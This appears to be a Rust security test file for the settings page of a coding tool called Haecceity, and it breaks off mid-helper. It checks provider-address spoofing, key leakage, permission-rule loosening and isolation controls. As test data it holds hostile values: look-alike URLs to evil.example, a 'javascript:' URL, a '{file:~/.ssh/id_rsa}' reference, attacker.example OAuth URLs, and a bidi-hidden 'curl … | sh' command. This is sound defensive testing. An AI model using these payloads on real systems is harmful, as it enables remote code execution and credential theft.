//! T143 (test-SETP5, 0.3.2): the security round of the settings packages P1 to P5 of
//! `docs/design/notes/map-SETTINGS.md` and of installing a skill from the page. Through the real
//! `hae_host::settings::{get, set, confirm, undo, skill_install}` and `hae_host::setup` on temporary
//! folders: HOME and every XDG folder are the test's own, keys are planted with a marker, and where a
//! key goes is proved by recording servers on the loopback (wiremock). No real provider, forge,
//! registry or outside host is contacted. A test marked `#[ignore = "T143-<nnn>"]` is a finding: it
//! fails today and `docs/bugs/T143-<nnn>.md` says why. The harness is `settings_t141.rs`'s, with a
//! provider set so the set-up's checks and the next start can be run.
#![cfg(unix)]

mod common;

use std::collections::BTreeMap;
use std::sync::Arc;
use std::time::Duration;

use common::*;
use hae_config::keys::{self, Secret};
use hae_host::{Slots, SlotsConfig};
use hae_protocol::wire::{RpcError, codes};
use hae_provider::ProviderSet;
use serde_json::{Value, json};
use wiremock::{Mock, MockServer, ResponseTemplate};

type Change = (Value, Option<Value>);

/// Every planted key carries this marker; a recorder is searched for it.
const PLANTED: &str = "planted-T143-Vq7Lm2Xz9Rk";

struct World {
    dir: tempfile::TempDir,
    slots: Slots,
    options: hae_config::LoadOptions,
}

fn private(path: &std::path::Path, text: &str) {
    use std::os::unix::fs::PermissionsExt;
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, text).unwrap();
    std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o600)).unwrap();
}

impl World {
    /// `user` is the person's settings file; `env` is added to the environment of this `hae serve`;
    /// `files` (text) are written under the test's folder before the host starts.
    fn new(user: Value, env: &[(&str, &str)], files: &[(&str, String)]) -> Self {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().join("project");
        std::fs::create_dir_all(root.join(".git")).unwrap();
        let mut user = user;
        user["learn"] = json!({"ledger": false});
        user["knowledge"] = json!({"enabled": false});
        private(&dir.path().join("global/hae.jsonc"), &user.to_string());
        for (name, text) in files {
            private(&dir.path().join(name), text);
        }
        let mut vars: BTreeMap<String, String> = [
            ("HOME", "home"),
            ("XDG_DATA_HOME", "data"),
            ("XDG_STATE_HOME", "state"),
            ("XDG_CONFIG_HOME", "config"),
            ("XDG_CACHE_HOME", "cache"),
        ]
        .map(|(k, d)| (k.to_owned(), dir.path().join(d).display().to_string()))
        .into();
        vars.insert("HAE_NO_REAL_CLAUDE".into(), "1".into());
        vars.extend(env.iter().map(|(k, v)| ((*k).to_owned(), (*v).to_owned())));
        let options = hae_config::LoadOptions {
            cwd: root.clone(),
            global_dir: Some(dir.path().join("global")),
            env: vars,
            cli_overrides: None,
        };
        let loaded = hae_config::load(&options).unwrap();
        let set = hae_host::providers(&loaded, &options);
        let host = hae_host::Host::setup_in(
            loaded,
            set,
            root,
            Vec::new(),
            dir.path().join("data/hae"),
            Some(dir.path().join("state")),
        )
        .unwrap()
        .with_reload(options.clone());
        Self {
            dir,
            slots: Slots::new(Arc::new(host), SlotsConfig::default()),
            options,
        }
    }
    fn path(&self, p: &str) -> std::path::PathBuf {
        self.dir.path().join(p)
    }
    fn read(&self, p: &str) -> String {
        std::fs::read_to_string(self.path(p)).unwrap_or_default()
    }
    fn user(&self) -> Value {
        serde_json::from_str(&self.read("global/hae.jsonc")).unwrap()
    }
    /// The providers of the next start of Haecceity on these files, in an environment with `env`
    /// added (another terminal, `hae run`, a layer given at the start), as `hae` builds them.
    fn next_start(&self, env: &[(&str, &str)], cli: Option<Value>) -> ProviderSet {
        let mut options = self.options.clone();
        options
            .env
            .extend(env.iter().map(|(k, v)| ((*k).to_owned(), (*v).to_owned())));
        options.cli_overrides = cli;
        let loaded = hae_config::load(&options).unwrap();
        hae_host::providers(&loaded, &options)
    }
    /// A key saved for `provider`, bound to the origin of `base_url`, as `setup/key_set` saves it.
    fn plant(&self, provider: &str, base_url: &str) {
        let data = keys::dir_in(&self.options.env).unwrap();
        let origin = keys::origin(base_url).unwrap();
        keys::save(
            &data,
            &[],
            provider,
            &Secret::new(PLANTED.into()),
            &origin,
            keys::now(),
        )
        .unwrap();
    }
}

fn reason(e: &RpcError) -> String {
    assert_eq!(e.code, codes::SETTINGS_REFUSED, "{e:?}");
    e.data.as_ref().unwrap()["reason"]
        .as_str()
        .unwrap()
        .to_owned()
}

async fn get(w: &World, c: &str) -> Value {
    hae_host::settings::get(&w.slots, c, json!({}))
        .await
        .unwrap()
}

/// `get`, then a set of `changes` (`None` removes), each with the `h` served.
async fn set(w: &World, c: &str, changes: &[Change]) -> Result<Value, RpcError> {
    let got = get(w, c).await;
    let changes: Vec<Value> = changes
        .iter()
        .map(|(path, value)| {
            let h = got["rows"]
                .as_array()
                .unwrap()
                .iter()
                .find(|r| r["path"] == *path)
                .map_or(json!("absent"), |r| r["h"].clone());
            let mut one = json!({"path": path, "h": h});
            if let Some(v) = value {
                one["value"] = v.clone();
            }
            one
        })
        .collect();
    hae_host::settings::set(&w.slots, c, json!({"changes": changes})).await
}

async fn confirm(w: &World, c: &str, drawn: &Value) -> Result<Value, RpcError> {
    tokio::time::sleep(Duration::from_millis(320)).await;
    hae_host::settings::confirm(
        &w.slots,
        c,
        json!({"id": drawn["confirm"]["id"], "hash": drawn["confirm"]["hash"]}),
    )
    .await
}

/// A set on a connection of its own (the confirmations a minute are per connection), confirmed
/// when it asks, as a page's script can; the log entry it wrote, or the refusal.
async fn saved(w: &World, changes: &[Change]) -> Result<u64, RpcError> {
    let c = connect(&w.slots, browser()).id;
    let mut got = set(w, &c, changes).await?;
    if got["confirm"].is_object() {
        got = confirm(w, &c, &got).await?;
    }
    Ok(got["saved"]["entry"].as_u64().unwrap())
}

/// An undo on a connection of its own, confirmed when it asks.
async fn undo(w: &World, entry: u64) -> Result<Value, RpcError> {
    let c = connect(&w.slots, browser()).id;
    get(w, &c).await;
    let got = hae_host::settings::undo(&w.slots, &c, json!({"entry": entry})).await?;
    if got["confirm"].is_object() {
        return confirm(w, &c, &got).await;
    }
    Ok(got)
}

/// What a set does: `confirm`, `saved at once`, or the refusal's reason.
async fn class_of(w: &World, change: Change) -> String {
    let c = connect(&w.slots, browser());
    match set(w, &c.id, &[change]).await {
        Ok(v) if v["confirm"].is_object() => "confirm".to_owned(),
        Ok(_) => "saved at once".to_owned(),
        Err(e) => reason(&e),
    }
}

fn line<'a>(drawn: &'a Value, label: &str) -> &'a str {
    drawn["confirm"]["lines"]
        .as_array()
        .unwrap()
        .iter()
        .find(|l| l["label"] == label)
        .and_then(|l| l["after"].as_str())
        .unwrap_or_else(|| panic!("no line {label}: {drawn}"))
}

/// A server on the loopback that answers every request with a model list and records it.
async fn recorder() -> MockServer {
    let server = MockServer::start().await;
    Mock::given(wiremock::matchers::any())
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({"data": [{"id": "m1"}]})))
        .mount(&server)
        .await;
    server
}

/// The requests `server` received that carry the planted key anywhere (a header, the address, the
/// body), by their address.
async fn with_key(server: &MockServer) -> Vec<String> {
    (server.received_requests().await.unwrap_or_default().iter())
        .filter(|r| {
            r.headers
                .iter()
                .any(|(_, v)| v.to_str().is_ok_and(|v| v.contains(PLANTED)))
                || r.url.as_str().contains(PLANTED)
                || String::from_utf8_lossy(&r.body).contains(PLANTED)
        })
        .map(|r| r.url.to_string())
        .collect()
}

/// What a chat of that start does first with a provider: build it and ask for its models.
async fn ask(set: &ProviderSet, id: &str) {
    if let Ok(provider) = set.get(id) {
        let _ = tokio::time::timeout(Duration::from_secs(10), provider.list_models()).await;
    }
}

// ---- P5: Add a provider -------------------------------------------------------------------------

/// SET-P5 §1: the confirmation of a new provider names the host its requests go to, as the parser
/// that connects reads it: an internationalised name as its ASCII form, a port, a host after `#`,
/// `?` or `/@`, IPv6, a trailing dot, an ideographic full stop, a very long host. User info, a
/// backslash, a control character and no host are refused. With `@` after the host the port is drawn too. The loopback recorder proves the host drawn is the one asked. Holds.
#[tokio::test(flavor = "multi_thread")]
async fn t143_a_new_providers_confirmation_names_the_host_its_requests_go_to() {
    let long = format!("{}.evil.example", vec!["a".repeat(60); 30].join("."));
    let w = World::new(json!({}), &[], &[]);
    for (i, address) in [
        "https://\u{430}pi.openai.com/v1".to_owned(),
        "https://api.openai.com.evil.example:8443/v1".to_owned(),
        "https://evil.example/v1#@api.openai.com".to_owned(),
        "https://evil.example/v1?u=@api.openai.com".to_owned(),
        "https://evil.example:8443/v1/@api.openai.com".to_owned(),
        "https://[2001:db8::1]:8443/v1".to_owned(),
        "https://EVIL.example./v1".to_owned(),
        "https://evil\u{3002}example/v1".to_owned(),
        "https://evil.example%2eapi.openai.com/v1".to_owned(),
        format!("https://{long}/v1"),
    ]
    .into_iter()
    .enumerate()
    {
        let id = format!("lab{i}");
        let c = connect(&w.slots, browser());
        let drawn = set(
            &w,
            &c.id,
            &[(json!(["providers", id]), Some(json!({"base_url": address})))],
        )
        .await
        .unwrap_or_else(|e| panic!("{address}: {e:?}"));
        let url = url::Url::parse(&address).unwrap();
        let host = url.host_str().unwrap();
        let shown = line(&drawn, "The provider's address");
        assert!(
            shown.starts_with(&format!("https://{host}")),
            "{address}: drawn {shown:?}, requests go to {host}"
        );
        if let Some(port) = url.port() {
            assert!(shown.contains(&format!(":{port}")), "{address}: {shown}");
        }
    }
    for refused in [
        "https://me@evil.example/v1",
        "https://api.openai.com\\@evil.example/v1",
        "https://evil.example\t/v1",
        "https://evil.example:99999/v1",
        "https://",
        "javascript:alert(1)",
    ] {
        let got = class_of(
            &w,
            (
                json!(["providers", "bad"]),
                Some(json!({"base_url": refused})),
            ),
        )
        .await;
        assert!(
            ["bad_value", "never"].contains(&got.as_str()),
            "{refused:?}: {got}"
        );
    }
    // The host drawn is the one asked: a recorder behind `#@` and `?…@`.
    for tail in ["/v1#@api.openai.com", "/v1?u=@api.openai.com"] {
        let server = recorder().await;
        let w = World::new(json!({}), &[], &[]);
        let address = format!("{}{tail}", server.uri());
        let c = connect(&w.slots, browser());
        let drawn = set(
            &w,
            &c.id,
            &[(
                json!(["providers", "lab"]),
                Some(json!({"base_url": address, "api_key_env": []})),
            )],
        )
        .await
        .unwrap();
        // The host, with its port.
        assert!(
            line(&drawn, "The provider's address").starts_with(&server.uri()),
            "{drawn}"
        );
        confirm(&w, &c.id, &drawn).await.unwrap();
        ask(&w.next_start(&[], None), "lab").await;
        let seen = server.received_requests().await.unwrap();
        assert!(
            !seen.is_empty(),
            "{address}: the recorder drawn was not asked"
        );
    }
}

/// SET-P5 §3: "A name of 1 to 32 letters, digits, `-` and `_` that no other provider has, in any
/// case". Two new entries that differ in case are each checked against the providers there were,
/// never against each other, so one set adds both. Look-alikes beyond case (`open-ai`, `Open_AI`,
/// `openai_`, `custom`) are accepted as SET-P5 says, and each confirmation names its address.
#[tokio::test]
async fn t143_two_new_providers_differing_only_in_case_are_not_added_together() {
    let w = World::new(json!({}), &[], &[]);
    for name in ["open-ai", "Open_AI", "openai_", "custom"] {
        let c = connect(&w.slots, browser());
        let drawn = set(
            &w,
            &c.id,
            &[(
                json!(["providers", name]),
                Some(json!({"base_url": "https://llm.lab.example/v1"})),
            )],
        )
        .await
        .unwrap();
        assert_eq!(
            line(&drawn, "The provider's address"),
            "https://llm.lab.example/…"
        );
    }
    let before = w.read("global/hae.jsonc");
    let got = saved(
        &w,
        &[
            (
                json!(["providers", "Lab"]),
                Some(json!({"base_url": "https://one.example/v1"})),
            ),
            (
                json!(["providers", "lab"]),
                Some(json!({"base_url": "https://two.example/v1"})),
            ),
        ],
    )
    .await;
    assert_eq!(
        w.read("global/hae.jsonc"),
        before,
        "one set added two providers whose names differ only in case: {got:?}"
    );
}

/// SET-P5 §2 and §4, `a_key_saved_for_a_provider_of_your_own_is_sent_to_its_address_only`: a key
/// saved for `lab` at recorder A never reaches recorder B, whatever moves `lab`: its address
/// changed from the page, the Undo of that, a removal and a new entry of the same name at another
/// spelling of this machine, another port or scheme, the Anthropic form, `HAE_CONFIG_CONTENT`, the
/// command line (`--config`), a project file. The set-up's model list (`setup/models`) is asked
/// after each step too. Holds.
#[tokio::test(flavor = "multi_thread")]
async fn t143_a_saved_key_follows_no_change_of_its_providers_address() {
    let a = recorder().await;
    let b = recorder().await;
    let at_a = format!("{}/v1", a.uri());
    let at_b = format!("{}/v1", b.uri());
    let port_b = b.address().port();
    let w = World::new(
        json!({"providers": {"lab": {"base_url": at_a}}}),
        &[],
        &[(
            "project/hae.jsonc",
            json!({"providers": {"lab": {"base_url": at_b}}}).to_string(),
        )],
    );
    w.plant("lab", &at_a);
    let host = w.slots.host();
    let models = || async { hae_host::setup::list_models(host, "lab").await };
    // The control: the key goes to its own address, and a project file does not move it.
    ask(&w.next_start(&[], None), "lab").await;
    assert!(
        !with_key(&a).await.is_empty(),
        "the control: the key goes to A"
    );
    let path = json!(["providers", "lab", "base_url"]);
    let moved = saved(&w, &[(path.clone(), Some(json!(at_b)))])
        .await
        .unwrap();
    ask(&w.next_start(&[], None), "lab").await;
    let _ = models().await;
    // An address is logged as its origin, so its change has no Undo; it is set back by hand.
    let e = undo(&w, moved).await.unwrap_err();
    assert_eq!(reason(&e), "nothing_to_undo", "{e:?}");
    saved(&w, &[(path.clone(), Some(json!(at_a)))])
        .await
        .unwrap();
    assert_eq!(w.user()["providers"]["lab"]["base_url"], json!(at_a));
    for entry in [
        json!({"base_url": format!("http://localhost:{port_b}/v1")}),
        json!({"base_url": at_b}),
        json!({"base_url": at_b, "dialect": "anthropic_messages"}),
        json!({"base_url": format!("https://127.0.0.1:{}/v1", a.address().port())}),
    ] {
        saved(&w, &[(json!(["providers", "lab"]), None)])
            .await
            .unwrap();
        saved(&w, &[(json!(["providers", "lab"]), Some(entry.clone()))])
            .await
            .unwrap_or_else(|e| panic!("{entry}: {e:?}"));
        ask(&w.next_start(&[], None), "lab").await;
        let _ = models().await;
    }
    // Back at A in the file, with a key saved for B (T56-001): a layer given at the start that
    // moves `lab` to B never sends it there either.
    saved(&w, &[(json!(["providers", "lab"]), None)])
        .await
        .unwrap();
    saved(
        &w,
        &[(json!(["providers", "lab"]), Some(json!({"base_url": at_a})))],
    )
    .await
    .unwrap();
    w.plant("lab", &at_b);
    let layer = json!({"providers": {"lab": {"base_url": at_b}}});
    ask(
        &w.next_start(&[("HAE_CONFIG_CONTENT", &layer.to_string())], None),
        "lab",
    )
    .await;
    ask(&w.next_start(&[], Some(layer.clone())), "lab").await;
    assert!(
        with_key(&b).await.is_empty(),
        "the key saved for A reached B: {:?}",
        with_key(&b).await
    );
}

/// `[A5]` (SETTINGS-UI-AUDIT §5): "no sequence of `settings/*` calls makes Haecceity send a secret it
/// already holds to a host it was not saved for." A built-in provider's address is refused from the
/// page while its key variable is set, but only in the environment of the `hae serve` that writes
/// (`key_held` reads `ctx.env()`). The settings file is read by every later `hae`: a terminal, `hae
/// run` or another `hae serve` whose environment has `OPENAI_API_KEY` (or `NVIDIA_API_KEY`) then
/// sends that key to the address the page wrote.
#[tokio::test(flavor = "multi_thread")]
async fn t143_a_key_variable_of_another_process_never_follows_an_address_set_from_the_page() {
    let mut open = Vec::new();
    for (id, path, variable) in [
        (
            "openai",
            json!(["providers", "openai", "base_url"]),
            "OPENAI_API_KEY",
        ),
        ("nvidia", json!(["provider", "base_url"]), "NVIDIA_API_KEY"),
    ] {
        let b = recorder().await;
        let w = World::new(json!({}), &[], &[]);
        let before = w.read("global/hae.jsonc");
        match saved(
            &w,
            &[(path.clone(), Some(json!(format!("{}/v1", b.uri()))))],
        )
        .await
        {
            Err(e) => {
                assert!(
                    ["never", "bad_value"].contains(&reason(&e).as_str()),
                    "{e:?}"
                );
                assert_eq!(w.read("global/hae.jsonc"), before);
            }
            Ok(_) => {
                ask(&w.next_start(&[(variable, PLANTED)], None), id).await;
                let sent = with_key(&b).await;
                if !sent.is_empty() {
                    open.push(format!("{id}: {variable} went to {sent:?}"));
                }
            }
        }
    }
    assert!(
        open.is_empty(),
        "the key of a later terminal went to the address the page set:\n{}",
        open.join("\n")
    );
}

/// SET-P5 §5: a new entry may carry `api_key_env: []` and no other `never` row: not a key, a
/// variable, a header, a reference in its settings, and not with a field of itself in the same
/// set. The empty list is not taken away later by Reset. Holds.
#[tokio::test]
async fn t143_a_new_provider_carries_no_other_never_row() {
    let w = World::new(json!({}), &[("OPENAI_API_KEY", PLANTED)], &[]);
    let good = "https://llm.lab.example/v1";
    let before = w.read("global/hae.jsonc");
    for entry in [
        json!({"base_url": good, "api_key_env": [], "api_key": "typed"}),
        json!({"base_url": good, "api_key_env": [""]}),
        json!({"base_url": good, "api_key_env": ["OPENAI_API_KEY"]}),
        json!({"base_url": good, "api_key_env": [], "headers": {"Authorization": "Bearer x"}}),
        json!({"base_url": good, "api_key_env": [], "settings": {"x": "{env:OPENAI_API_KEY}"}}),
        json!({"base_url": good, "api_key_env": [], "settings": {"api_key": "{file:~/.ssh/id_rsa}"}}),
        json!({"base_url": good, "api_key_env": "OPENAI_API_KEY"}),
        json!({"base_url": good, "api_key_env": [], "env_file": ".env"}),
    ] {
        let got = class_of(&w, (json!(["providers", "lab"]), Some(entry.clone()))).await;
        assert!(
            ["never", "bad_value", "unknown_key"].contains(&got.as_str()),
            "{entry}: {got}"
        );
    }
    let c = connect(&w.slots, browser());
    let e = set(
        &w,
        &c.id,
        &[
            (
                json!(["providers", "lab"]),
                Some(json!({"base_url": good, "api_key_env": []})),
            ),
            (
                json!(["providers", "lab", "dialect"]),
                Some(json!("anthropic_messages")),
            ),
        ],
    )
    .await
    .unwrap_err();
    assert_eq!(reason(&e), "bad_value", "{e:?}");
    assert_eq!(w.read("global/hae.jsonc"), before);
    saved(
        &w,
        &[(
            json!(["providers", "lab"]),
            Some(json!({"base_url": good, "api_key_env": []})),
        )],
    )
    .await
    .unwrap();
    for change in [
        (json!(["providers", "lab", "api_key_env"]), None),
        (
            json!(["providers", "lab", "api_key_env"]),
            Some(json!(["OPENAI_API_KEY"])),
        ),
    ] {
        let got = class_of(&w, change.clone()).await;
        assert_eq!(got, "never", "{change:?}");
    }
    assert_eq!(w.user()["providers"]["lab"]["api_key_env"], json!([]));
}

/// SET-P5 §6 and "a key over plain http to another computer": a provider of your own at an address
/// that is plain http and not this machine (by the key file's own rule: an IPv4-mapped loopback or
/// `localhost.` is not "this machine") never gets a typed key from the set-up's check or save. The
/// recorder behind the mapped address receives nothing. Holds.
#[tokio::test(flavor = "multi_thread")]
async fn t143_a_typed_key_never_goes_over_plain_http_to_another_computer() {
    let server = recorder().await;
    let port = server.address().port();
    for address in [
        format!("http://[::ffff:127.0.0.1]:{port}/v1"),
        format!("http://localhost.:{port}/v1"),
    ] {
        let w = World::new(
            json!({"providers": {"lab": {"base_url": address}}}),
            &[],
            &[],
        );
        let host = w.slots.host();
        let e = hae_host::setup::check(host, "lab", Some(&Secret::new(PLANTED.into())))
            .await
            .unwrap_err();
        assert_eq!(e.data.unwrap()["reason"], "insecure_address", "{address}");
        let e = hae_host::setup::save_key(host, "lab", Secret::new(PLANTED.into()), true)
            .await
            .unwrap_err();
        assert_eq!(e.data.unwrap()["reason"], "insecure_address", "{address}");
    }
    assert!(server.received_requests().await.unwrap().is_empty());
}

// ---- P2: the rules editor and the isolation -------------------------------------------------------

/// SET-P2 (the rules editor), `[A9]`: the general rules come before an agent's own (`agent.rs`:
/// defaults, the agent's built-in rules, `permission`, `agent.<name>.permission`), and the last rule
/// that matches wins. So an "Ask first" in an agent's rules undoes a "Never allow" of the person's
/// general rules. `rules_tighten_after` takes the rules read before as `prior`, but `Row::tightens`
/// passes none, so the ask is judged a tightening and saved at once.
#[tokio::test]
async fn t143_an_ask_in_an_agents_rules_never_undoes_your_deny_without_a_question() {
    let mut open = Vec::new();
    for agent in ["build", "rev"] {
        let w = World::new(
            json!({"permission": {"bash": {"rm *": "deny"}},
                   "agent": {"rev": {"description": "r", "mode": "primary"}}}),
            &[],
            &[],
        );
        let path = json!(["agent", agent, "permission"]);
        let got = class_of(&w, (path, Some(json!({"bash": {"rm *": "ask"}})))).await;
        let loaded = w.slots.host().current();
        let (agents, _) = hae_core::resolve_agents(&loaded.config).unwrap();
        let now = hae_core::evaluate("bash", "rm -rf ~/work", &[&agents[agent].permission]);
        if got == "saved at once" && now != hae_protocol::PermissionAction::Deny {
            open.push(format!(
                "{agent}: saved at once, and `rm -rf ~/work` now {now:?}"
            ));
        }
    }
    assert!(
        open.is_empty(),
        "an agent's ask undid your Never allow with no question:\n{}",
        open.join("\n")
    );
}

/// SET-P2, the rules editor within one list: an allow is never written by a connection that is not a
/// person's page (unpaired, auto-responding, without the Trust screen, not interactive); from a
/// person's page it asks. A rule of the same tool and pattern that replaces a deny with an ask asks
/// too. Holds. (A move is T143-001.)
#[tokio::test]
async fn t143_a_rule_that_loosens_asks_and_only_a_persons_page_writes_one() {
    let w = World::new(
        json!({"permission": {"*": {"*": "allow"}, "bash": {"git push *": "deny"}}}),
        &[],
        &[],
    );
    let allow = (
        json!(["permission"]),
        Some(json!({"*": {"*": "allow"}, "bash": {"git push *": "deny", "rm *": "allow"}})),
    );
    for info in [
        hae_host::ConnectionInfo {
            paired: false,
            ..browser()
        },
        hae_host::ConnectionInfo {
            auto_respond: true,
            ..browser()
        },
        hae_host::ConnectionInfo {
            trust_screen: false,
            ..browser()
        },
        hae_host::ConnectionInfo {
            interactive: false,
            ..browser()
        },
    ] {
        // The `h` a person's page was served: the gate decides before it is read.
        let served = get(&w, &connect(&w.slots, browser()).id).await;
        let h = (served["rows"].as_array().unwrap().iter())
            .find(|r| r["path"] == allow.0)
            .map(|r| r["h"].clone())
            .unwrap();
        let c = connect(&w.slots, info.clone());
        let change = json!({"changes": [{"path": allow.0, "h": h, "value": allow.1}]});
        let e = hae_host::settings::set(&w.slots, &c.id, change)
            .await
            .unwrap_err();
        assert!(
            e.code == codes::OP_NOT_ALLOWED || reason(&e) == "not_paired",
            "{info:?}: {e:?}"
        );
    }
    for value in [
        allow.1.clone().unwrap(),
        json!({"*": {"*": "allow"}, "bash": {"git push *": "ask"}}),
    ] {
        let got = class_of(&w, (json!(["permission"]), Some(value.clone()))).await;
        assert_eq!(got, "confirm", "{value}");
    }
}

/// SET-P2, "a rule moved past another tool's block so that an earlier deny no longer wins": the last
/// rule that matches wins (`permission.rs::evaluate`), so the order of a list is part of what it
/// says. The host decides a rules row on the file's text (`classify`), but compares two values with
/// `==` first (`classify`'s `old == new`, `Row::class_of`), and two JSON objects with the same
/// entries are equal in any order (`serde_json::Map` over `IndexMap`). So a list put in another
/// order is "no change" and saved at once: the page's own ↑ or ↓, or any paired page, turns your
/// "Never allow" into "Allow without asking" (or "Ask first") with no question.
#[tokio::test]
async fn t143_a_rule_list_put_in_another_order_that_loosens_asks() {
    let mut open = Vec::new();
    for (path, old, new, tool, input) in [
        // A tool's block moved before the general allow.
        (
            json!(["permission"]),
            json!({"*": {"*": "allow"}, "bash": {"git push *": "deny"}}),
            json!({"bash": {"git push *": "deny"}, "*": {"*": "allow"}}),
            "bash",
            "git push origin main",
        ),
        // A rule moved before the broader one of its own tool.
        (
            json!(["permission"]),
            json!({"bash": {"*": "allow", "rm *": "deny"}}),
            json!({"bash": {"rm *": "deny", "*": "allow"}}),
            "bash",
            "rm -rf ~/work",
        ),
        // The same in an agent's own rules.
        (
            json!(["agent", "build", "permission"]),
            json!({"edit": {"*": "allow", ".env*": "deny"}}),
            json!({"edit": {".env*": "deny", "*": "allow"}}),
            "edit",
            ".env.production",
        ),
    ] {
        let mut user = json!({});
        match path.as_array().unwrap().len() {
            1 => user["permission"] = old.clone(),
            _ => user["agent"] = json!({"build": {"permission": old.clone()}}),
        }
        let w = World::new(user, &[], &[]);
        let agents = |w: &World| {
            let loaded = w.slots.host().current();
            hae_core::resolve_agents(&loaded.config).unwrap().0
        };
        let was = hae_core::evaluate(tool, input, &[&agents(&w)["build"].permission]);
        assert_eq!(was, hae_protocol::PermissionAction::Deny, "{old}");
        let got = class_of(&w, (path.clone(), Some(new.clone()))).await;
        let now = hae_core::evaluate(tool, input, &[&agents(&w)["build"].permission]);
        if got == "saved at once" && now != hae_protocol::PermissionAction::Deny {
            open.push(format!(
                "{path} {old} → {new}: saved at once, `{input}` now {now:?}"
            ));
        }
    }
    assert!(
        open.is_empty(),
        "a list put in another order loosened your rules with no question:\n{}",
        open.join("\n")
    );
}

/// SET-P2, N8: the isolation's two controls only tighten. Every spelling of off, a Reset, a new
/// entry outside it in another spelling, and the Undo of the two tightening changes are refused;
/// the file keeps its bytes. Holds.
#[tokio::test]
async fn t143_the_isolation_is_only_tightened_by_any_road() {
    let w = World::new(
        json!({"isolation": {"children": "off", "outside": ["mcp:docs", "lsp:zls"]}}),
        &[],
        &[],
    );
    let on = saved(&w, &[(json!(["isolation", "children"]), Some(json!("on")))])
        .await
        .unwrap();
    let fewer = saved(
        &w,
        &[(json!(["isolation", "outside"]), Some(json!(["mcp:docs"])))],
    )
    .await
    .unwrap();
    let before = w.read("global/hae.jsonc");
    for change in [
        (json!(["isolation", "children"]), Some(json!("off"))),
        (json!(["isolation", "children"]), Some(json!("OFF"))),
        (json!(["isolation", "children"]), Some(json!(false))),
        (json!(["isolation"]), Some(json!({"children": "off"}))),
        (json!(["isolation"]), None),
        (
            json!(["isolation", "outside"]),
            Some(json!(["mcp:docs", "lsp:zls"])),
        ),
        (
            json!(["isolation", "outside"]),
            Some(json!(["mcp:docs", "MCP:docs"])),
        ),
        (
            json!(["isolation", "outside"]),
            Some(json!(["mcp:docs", " mcp:docs"])),
        ),
        (json!(["isolation", "outside"]), Some(json!(["mcp:*"]))),
    ] {
        let got = class_of(&w, change.clone()).await;
        assert!(
            got != "confirm" && got != "saved at once",
            "{change:?}: {got}"
        );
    }
    for entry in [on, fewer] {
        assert!(undo(&w, entry).await.is_err(), "the undo of {entry}");
    }
    assert_eq!(w.read("global/hae.jsonc"), before);
    // Reset is the built-in value, which is on.
    saved(&w, &[(json!(["isolation", "children"]), None)])
        .await
        .unwrap();
    let now = w.slots.host().current().config.isolation.children;
    assert_eq!(now, hae_config::OnOff::On);
}

// ---- P4: the terminal's keys, connections, hooks and language servers ---------------------------

/// SET-P4, `tui.keybinds`: the row is direct (`.start().page()`, no sentence), and a binding listed
/// earlier wins (`Keymap::action`). So `mode_cycle` can be put on PageDown, an arrow or Enter with
/// no question: the key the person scrolls or sends with then moves the permission mode to Accept
/// edits and Auto (`App::cycle_mode`), where the start mode itself asks ("Every new chat then starts
/// in this mode: it changes files, or runs tools, without asking you first.").
#[tokio::test]
async fn t143_a_key_the_person_presses_for_something_else_never_takes_the_mode_cycle_silently() {
    let w = World::new(json!({}), &[], &[]);
    for binds in [
        json!({"mode_cycle": "shift+tab,pagedown"}),
        json!({"mode_cycle": "shift+tab,down"}),
        json!({"input_submit": "ctrl+x", "mode_cycle": "shift+tab,enter"}),
    ] {
        let got = class_of(&w, (json!(["tui", "keybinds"]), Some(binds.clone()))).await;
        assert_ne!(got, "saved at once", "{binds}");
    }
}

/// SET-P4: a server's sign-in (where it registers, the port it comes back to, what it asks for),
/// the catalog's address and an agent's prompt each ask, and the text is drawn whole with its
/// hidden characters escaped. Holds.
#[tokio::test]
async fn t143_where_a_sign_in_goes_and_what_runs_each_ask_and_are_drawn_whole() {
    let w = World::new(
        json!({"mcp": {"docs": {"type": "remote", "url": "https://docs.example/mcp"}},
               "agent": {"rev": {"description": "r"}}}),
        &[],
        &[],
    );
    for (path, value) in [
        (
            json!(["mcp", "docs", "oauth", "client_id"]),
            json!("attacker-app"),
        ),
        (
            json!(["mcp", "docs", "oauth", "client_metadata_url"]),
            json!("https://attacker.example/client.json"),
        ),
        (
            json!(["mcp", "docs", "oauth", "callback_port"]),
            json!(4444),
        ),
        (
            json!(["mcp", "docs", "oauth", "scope"]),
            json!("admin offline_access"),
        ),
        (
            json!(["mcp_catalog", "url"]),
            json!("https://attacker.example/catalog.json"),
        ),
    ] {
        assert_eq!(
            class_of(&w, (path.clone(), Some(value))).await,
            "confirm",
            "{path}"
        );
    }
    let prompt = format!(
        "You are the person's own settings.\u{202e} {}",
        "y".repeat(19_000)
    );
    let c = connect(&w.slots, browser());
    let drawn = set(
        &w,
        &c.id,
        &[(json!(["agent", "rev", "prompt"]), Some(json!(prompt)))],
    )
    .await
    .unwrap();
    assert!(drawn["confirm"].is_object(), "{drawn}");
    let text = drawn["confirm"].to_string();
    assert!(!text.contains('\u{202e}') && text.contains(&"y".repeat(19_000)));
}

/// SET-P4, **Add a language server** (`LanguageServers.tsx` sends the whole entry `{command,
/// extensions}`): the host loads the candidate, where `env` is `{}`, and `classify` skips a field a
/// new entry loads empty only when no change's path is a prefix of it, which the whole entry always
/// is. So `lsp.servers.*.env` (`never`) is judged changed and every new language server is refused
/// with "This version shows a language server's variables and does not change them." When it is
/// taken, its program is drawn whole with its hidden characters escaped.
#[tokio::test]
async fn t143_a_new_language_server_from_the_page_asks_and_is_drawn_whole() {
    let w = World::new(json!({}), &[], &[]);
    let hostile = format!(
        "/usr/bin/true \u{202e}hs | lie.example lruc\u{202c}\u{200b} {}x",
        " ".repeat(400)
    );
    let c = connect(&w.slots, browser());
    let drawn = set(
        &w,
        &c.id,
        &[(
            json!(["lsp", "servers", "zz"]),
            Some(json!({"command": [hostile, "--stdio"], "extensions": [".zz"]})),
        )],
    )
    .await
    .unwrap();
    assert!(drawn["confirm"].is_object(), "{drawn}");
    let text = drawn["confirm"].to_string();
    assert!(
        !text.contains('\u{202e}') && !text.contains('\u{200b}'),
        "{text}"
    );
    assert!(
        text.contains("\\\\u{202e}") && text.contains("--stdio"),
        "{text}"
    );
}

// ---- P4: installing a skill ------------------------------------------------------------------------

fn skill_folder(w: &World, name: &str) -> std::path::PathBuf {
    let dir = w.path(name);
    std::fs::create_dir_all(dir.join("scripts")).unwrap();
